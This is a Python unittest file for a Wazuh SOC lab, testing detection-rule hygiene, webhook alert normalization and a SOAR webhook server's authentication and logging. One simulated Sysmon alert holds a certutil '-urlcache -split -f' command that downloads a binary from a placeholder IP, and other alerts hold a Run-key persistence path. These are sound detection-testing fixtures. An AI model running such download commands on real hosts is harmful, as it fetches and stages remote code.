import importlib.util
from http.server import ThreadingHTTPServer
import json
import os
from pathlib import Path
import re
import sys
import tempfile
import threading
import unittest
import urllib.error
import urllib.request
import xml.etree.ElementTree as ET


LAB_DIR = Path(__file__).resolve().parents[1]
INTERM_DIR = LAB_DIR.parent / "intermediate-lab"
SOC_STACK_DIR = LAB_DIR.parents[1] / "soc-stack-lab"


def _load_module(name, path):
    spec = importlib.util.spec_from_file_location(name, str(path))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


class TestRulesHygiene(unittest.TestCase):
    def test_rules_have_unique_ids_valid_levels_and_compilable_pcre2(self):
        seen_ids = set()
        rule_files = [
            (INTERM_DIR / "wazuh" / "rules" / "intermediate_rules.xml", True),
            (LAB_DIR / "wazuh" / "rules" / "advanced_rules.xml", True),
            (SOC_STACK_DIR / "wazuh" / "rules" / "local_rules.xml", False),
        ]
        for rule_file, require_mitre in rule_files:
            root = ET.fromstring(f"<root>{rule_file.read_text(encoding='utf-8')}</root>")
            rules = root.findall(".//rule")
            self.assertGreater(len(rules), 0, f"No rules in {rule_file}")
            for rule in rules:
                rid = rule.attrib.get("id")
                self.assertTrue(rid and rid.isdigit(), f"Invalid rule id in {rule_file}: {rid}")
                self.assertNotIn(rid, seen_ids, f"Duplicate rule id {rid}")
                seen_ids.add(rid)
                level = int(rule.attrib.get("level", "-1"))
                self.assertTrue(0 <= level <= 15, f"Out-of-range level {level} on rule {rid}")
                desc = rule.findtext("description")
                self.assertTrue(desc and desc.strip(), f"Missing description on rule {rid}")
                if require_mitre:
                    mitre_ids = [el.text.strip() for el in rule.findall("./mitre/id") if el.text]
                    self.assertGreater(len(mitre_ids), 0, f"Missing MITRE ID on rule {rid}")
                for pattern_el in (*rule.findall("./field"), *rule.findall("./regex")):
                    if pattern_el.attrib.get("type") == "pcre2" and pattern_el.text:
                        re.compile(pattern_el.text)
                if "frequency" in rule.attrib or "timeframe" in rule.attrib:
                    has_matched = (
                        rule.find("if_matched_sid") is not None
                        or rule.find("if_matched_group") is not None
                    )
                    self.assertTrue(
                        has_matched,
                        f"Rule {rid} in {rule_file} uses frequency/timeframe without if_matched_sid/if_matched_group",
                    )


class TestWebhookNormalization(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.webhook = _load_module(
            "custom_webhook",
            LAB_DIR / "wazuh" / "integrations" / "custom-webhook.py",
        )

    def test_windows_sysmon_network_and_hash_extraction(self):
        alert = {
            "id": "1700000000.1",
            "timestamp": "2026-12-08T00:00:00+0000",
            "rule": {"id": "100332", "level": 12, "description": "Sysmon IOC IP", "mitre": {"id": ["T1071"]}},
            "agent": {"id": "003", "name": "win11-vm", "ip": "192.168.1.40"},
            "data": {
                "win": {
                    "eventdata": {
                        "image": r"C:\Windows\System32\certutil.exe",
                        "commandLine": "certutil.exe -urlcache -split -f http://198.51.100.42/test.bin",
                        "sourceIp": "192.168.1.40",
                        "destinationIp": "198.51.100.42",
                        "hashes": "SHA256=ABCDEF0123,MD5=123456",
                    }
                }
            },
        }
        payload = self.webhook.build_payload(alert)
        self.assertEqual(payload["severity"], "critical")
        self.assertEqual(payload["observables"]["ips"], ["192.168.1.40", "198.51.100.42"])
        self.assertEqual(payload["observables"]["hashes"]["sha256_after"], "ABCDEF0123")
        self.assertEqual(payload["observables"]["hashes"]["md5_after"], "123456")
        self.assertEqual(payload["observables"]["path"], r"C:\Windows\System32\certutil.exe")
        self.assertIn("-urlcache", payload["observables"]["command_line"])

    def test_linux_fim_and_registry_key_extraction(self):
        alert = {
            "id": "1700000000.2",
            "rule": {"id": "100301", "level": 14, "description": "Hash IOC"},
            "agent": {"id": "001", "name": "wazuh-adv-target"},
            "syscheck": {
                "path": "/tmp/adv_ioc_payload.sh",
                "sha256_after": "f7936021484a35e31dbf29940bbed4aec32c754add1f4cf6ac7e06427e561512",
            },
            "data": {
                "win": {
                    "eventdata": {
                        "targetObject": r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Test"
                    }
                }
            },
        }
        payload = self.webhook.build_payload(alert)
        self.assertEqual(payload["severity"], "critical")
        self.assertEqual(payload["observables"]["path"], "/tmp/adv_ioc_payload.sh")
        self.assertIn("sha256_after", payload["observables"]["hashes"])
        self.assertIn("Run\\Test", payload["observables"]["registry_key"])


class TestSoarWebhookEndToEnd(unittest.TestCase):
    def test_auth_error_cases_rotation_and_webhook_cli_roundtrip(self):
        soar = _load_module("soar_server", LAB_DIR / "soar-webhook" / "server.py")
        webhook = _load_module("custom_webhook_e2e", LAB_DIR / "wazuh" / "integrations" / "custom-webhook.py")
        with tempfile.TemporaryDirectory() as td:
            log_file = Path(td) / "webhooks.jsonl"
            soar.LOG_PATH = log_file
            soar.TOKEN = "unit-test-secret-token"
            soar.MAX_LOG_BYTES = 260

            server = ThreadingHTTPServer(("127.0.0.1", 0), soar.Handler)
            port = server.server_address[1]
            thread = threading.Thread(target=server.serve_forever, daemon=True)
            thread.start()
            old_no_proxy = os.environ.get("NO_PROXY")
            old_argv = sys.argv
            try:
                os.environ["NO_PROXY"] = "127.0.0.1"
                base = f"http://127.0.0.1:{port}"
                opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
                with opener.open(f"{base}/health", timeout=3) as resp:
                    self.assertEqual(resp.status, 200)
                    self.assertEqual(resp.headers.get("X-Content-Type-Options"), "nosniff")
                    self.assertEqual(resp.headers.get("Cache-Control"), "no-store")

                for path, headers, body, expected_code in (
                    ("/unknown", {}, b"", 404),
                    ("/alerts", {"Authorization": "Bearer wrong", "Content-Type": "application/json"}, b"{}", 401),
                    ("/alerts", {"Authorization": "Bearer unit-test-secret-token", "Content-Type": "application/json"}, b"not-json", 400),
                ):
                    req = urllib.request.Request(f"{base}{path}", data=body, headers=headers, method="POST")
                    with self.assertRaises(urllib.error.HTTPError) as ctx:
                        opener.open(req, timeout=3)
                    self.assertEqual(ctx.exception.code, expected_code)
                    ctx.exception.close()

                alert_path = Path(td) / "alert.json"
                alert_path.write_text(
                    json.dumps(
                        {
                            "id": "1700000000.9",
                            "rule": {"id": "100301", "level": 14, "description": "IOC test"},
                            "agent": {"id": "002", "name": "macos-host"},
                            "syscheck": {"path": "/tmp/adv_ioc_payload.sh"},
                        }
                    ),
                    encoding="utf-8",
                )
                sys.argv = ["custom-webhook.py", str(alert_path), "unit-test-secret-token", f"{base}/alerts"]
                webhook.main()
                webhook.main()
                self.assertTrue(log_file.exists())
                self.assertTrue(Path(f"{log_file}.1").exists(), "Expected size-based JSONL rotation")

                # Fail closed when token is unset (HTTP 503) and reject non-JSON Content-Type (HTTP 415)
                bad_ct_req = urllib.request.Request(
                    f"{base}/alerts",
                    data=b"{}",
                    headers={"Authorization": "Bearer unit-test-secret-token", "Content-Type": "text/plain"},
                    method="POST",
                )
                with self.assertRaises(urllib.error.HTTPError) as ct_ctx:
                    opener.open(bad_ct_req, timeout=3)
                self.assertEqual(ct_ctx.exception.code, 415)
                ct_ctx.exception.close()

                soar.TOKEN = ""
                unauth_req = urllib.request.Request(
                    f"{base}/alerts",
                    data=b'{"id":"x"}',
                    headers={"Content-Type": "application/json"},
                    method="POST",
                )
                with self.assertRaises(urllib.error.HTTPError) as closed_ctx:
                    opener.open(unauth_req, timeout=3)
                self.assertEqual(closed_ctx.exception.code, 503)
                closed_ctx.exception.close()

                # Secret file resolution for custom-webhook.py
                secret_file = Path(td) / "soar_token"
                secret_file.write_text("unit-test-secret-token\n", encoding="utf-8")
                os.environ["SOAR_TOKEN_FILE"] = str(secret_file)
                soar.TOKEN = "unit-test-secret-token"
                try:
                    sys.argv = ["custom-webhook.py", str(alert_path), "read-from-secret-file", f"{base}/alerts"]
                    webhook.main()
                finally:
                    os.environ.pop("SOAR_TOKEN_FILE", None)
            finally:
                sys.argv = old_argv
                if old_no_proxy is None:
                    os.environ.pop("NO_PROXY", None)
                else:
                    os.environ["NO_PROXY"] = old_no_proxy
                server.shutdown()
                server.server_close()


if __name__ == "__main__":
    unittest.main()
